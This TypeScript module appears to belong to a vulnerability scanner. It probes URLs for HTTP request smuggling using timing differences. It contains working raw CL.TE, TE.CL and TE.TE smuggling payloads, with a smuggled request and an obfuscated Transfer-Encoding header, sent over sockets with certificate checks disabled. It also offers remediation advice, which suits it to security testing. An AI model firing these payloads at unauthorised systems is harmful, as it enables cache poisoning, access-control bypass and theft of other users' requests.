import { connect as tcpConnect, type Socket } from 'node:net';
import { connect as tlsConnect, type TLSSocket } from 'node:tls';
import type { Finding } from '../types.js';
import { buildFinding } from '../stages/stage-utils.js';

interface RawResponse {
  data: string;
  elapsedMs: number;
  timedOut: boolean;
  error?: string;
}

interface SmuggleProbe {
  variant: 'CL.TE' | 'TE.CL' | 'TE.TE';
  description: string;
  payload: Buffer;
}

export interface SmuggleDetection {
  url: string;
  host: string;
  vulnerable: boolean;
  variant?: string;
  evidence?: string;
  baselineMs: number;
  probeMs: number;
}

async function rawRequest(
  host: string,
  port: number,
  useTls: boolean,
  payload: Buffer,
  timeoutMs: number,
): Promise<RawResponse> {
  return new Promise<RawResponse>((resolve) => {
    const start = Date.now();
    let data = '';
    let settled = false;

    const socket: Socket | TLSSocket = useTls
      ? tlsConnect({ host, port, servername: host, rejectUnauthorized: false })
      : tcpConnect({ host, port });

    const deadline = setTimeout(() => {
      if (settled) return;
      settled = true;
      try { socket.destroy(); } catch { /* swallowed */ }
      resolve({ data, elapsedMs: Date.now() - start, timedOut: true });
    }, timeoutMs);

    const finish = (error?: string) => {
      if (settled) return;
      settled = true;
      clearTimeout(deadline);
      try { socket.destroy(); } catch { /* swallowed */ }
      const out: RawResponse = { data, elapsedMs: Date.now() - start, timedOut: false };
      if (error) out.error = error;
      resolve(out);
    };

    socket.on('data', (chunk: Buffer) => { data += chunk.toString('binary'); });
    socket.on('close', () => finish());
    socket.on('error', (err: Error) => finish(err.message));

    const send = () => {
      try { socket.write(payload); }
      catch (err) { finish((err as Error).message); }
    };

    if (useTls) {
      (socket as TLSSocket).once('secureConnect', send);
    } else {
      socket.once('connect', send);
    }
  });
}

function buildBaseline(host: string, path: string): Buffer {
  const raw =
    `POST ${path} HTTP/1.1\r\n` +
    `Host: ${host}\r\n` +
    `Content-Type: application/x-www-form-urlencoded\r\n` +
    `Content-Length: 4\r\n` +
    `Connection: keep-alive\r\n` +
    `\r\n` +
    `abcd`;
  return Buffer.from(raw, 'binary');
}

function buildClTe(host: string, path: string): Buffer {
  const smuggle = `GPOST /404 HTTP/1.1\r\nHost: ${host}\r\nContent-Length: 0\r\n\r\n`;
  const chunkBody = `5c\r\n${smuggle}0\r\n\r\n`;
  const raw =
    `POST ${path} HTTP/1.1\r\n` +
    `Host: ${host}\r\n` +
    `Content-Type: application/x-www-form-urlencoded\r\n` +
    `Content-Length: 4\r\n` +
    `Transfer-Encoding: chunked\r\n` +
    `Connection: keep-alive\r\n` +
    `\r\n` +
    chunkBody;
  return Buffer.from(raw, 'binary');
}

function buildTeCl(host: string, path: string): Buffer {
  const raw =
    `POST ${path} HTTP/1.1\r\n` +
    `Host: ${host}\r\n` +
    `Content-Type: application/x-www-form-urlencoded\r\n` +
    `Content-Length: 6\r\n` +
    `Transfer-Encoding: chunked\r\n` +
    `Connection: keep-alive\r\n` +
    `\r\n` +
    `0\r\n\r\nX`;
  return Buffer.from(raw, 'binary');
}

function buildTeTe(host: string, path: string): Buffer {
  const raw =
    `POST ${path} HTTP/1.1\r\n` +
    `Host: ${host}\r\n` +
    `Content-Type: application/x-www-form-urlencoded\r\n` +
    `Content-Length: 4\r\n` +
    `Transfer-Encoding: chunked\r\n` +
    `Transfer-encoding: x\r\n` +
    `Connection: keep-alive\r\n` +
    `\r\n` +
    `5c\r\nGPOST /404 HTTP/1.1\r\nHost: ${host}\r\nContent-Length: 0\r\n\r\n0\r\n\r\n`;
  return Buffer.from(raw, 'binary');
}

function resolvePort(url: URL): { port: number; useTls: boolean } {
  if (url.protocol === 'https:') {
    return { port: url.port ? Number(url.port) : 443, useTls: true };
  }
  return { port: url.port ? Number(url.port) : 80, useTls: false };
}

export async function detectSmuggling(
  urlStr: string,
  timeoutMs = 8000,
): Promise<SmuggleDetection | null> {
  let url: URL;
  try { url = new URL(urlStr); }
  catch { return null; }

  const host = url.hostname;
  const { port, useTls } = resolvePort(url);
  const path = (url.pathname + url.search) || '/';

  const baseline = await rawRequest(host, port, useTls, buildBaseline(host, path), timeoutMs);
  if (baseline.timedOut || baseline.error) return null;
  const baselineMs = baseline.elapsedMs;

  const probes: SmuggleProbe[] = [
    {
      variant: 'CL.TE',
      description: 'Content-Length front-end vs Transfer-Encoding back-end',
      payload: buildClTe(host, path),
    },
    {
      variant: 'TE.CL',
      description: 'Transfer-Encoding front-end vs Content-Length back-end',
      payload: buildTeCl(host, path),
    },
    {
      variant: 'TE.TE',
      description: 'Obfuscated Transfer-Encoding headers',
      payload: buildTeTe(host, path),
    },
  ];

  for (const probe of probes) {
    const result = await rawRequest(host, port, useTls, probe.payload, timeoutMs);

    if (result.timedOut && result.elapsedMs >= timeoutMs - 500) {
      return {
        url: urlStr,
        host,
        vulnerable: true,
        variant: probe.variant,
        evidence:
          `Baseline ${baselineMs}ms | ${probe.variant} probe hung until ` +
          `${timeoutMs}ms timeout | ${probe.description}`,
        baselineMs,
        probeMs: result.elapsedMs,
      };
    }

    if (!result.timedOut && result.elapsedMs > 2500 && result.elapsedMs > baselineMs * 3) {
      return {
        url: urlStr,
        host,
        vulnerable: true,
        variant: probe.variant,
        evidence:
          `Baseline ${baselineMs}ms | ${probe.variant} probe ${result.elapsedMs}ms ` +
          `(${(result.elapsedMs / Math.max(baselineMs, 1)).toFixed(1)}x) | ${probe.description}`,
        baselineMs,
        probeMs: result.elapsedMs,
      };
    }
  }

  return { url: urlStr, host, vulnerable: false, baselineMs, probeMs: 0 };
}

export async function runSmugglingScan(
  urls: string[],
  timeoutMs = 8000,
): Promise<Finding[]> {
  const findings: Finding[] = [];

  for (const urlStr of urls) {
    process.stderr.write(`[smuggling] Probing ${urlStr}\n`);
    const detection = await detectSmuggling(urlStr, timeoutMs);
    if (!detection || !detection.vulnerable) continue;

    let url: URL;
    try { url = new URL(urlStr); }
    catch { continue; }

    findings.push(
      buildFinding({
        host: detection.host,
        path: url.pathname,
        url: urlStr,
        severity: 'critical',
        category: 'injection',
        title: `HTTP Request Smuggling (${detection.variant})`,
        description:
          `Parser differential detected between front-end and back-end. ` +
          `The two tiers disagree on request boundaries, enabling queue poisoning, ` +
          `cache poisoning, ACL bypass, and cross-user request capture.`,
        evidence: detection.evidence ?? '',
        exploitability: 92,
        reproductionSteps: [
          `1. Baseline response: ${detection.baselineMs}ms`,
          `2. Send ${detection.variant} timed probe with dual TE/CL headers`,
          `3. Back-end hung for ${detection.probeMs}ms (vs baseline ${detection.baselineMs}ms)`,
          `4. Confirm with Burp HTTP Request Smuggler extension before exploitation.`,
        ],
        remediationHint:
          'Reject requests that carry both Transfer-Encoding and Content-Length. ' +
          'Normalize Transfer-Encoding parsing across every hop. ' +
          'Prefer HTTP/2 end-to-end.',
        source: 'differential',
        verified: true,
      }),
    );
  }

  return findings;
}
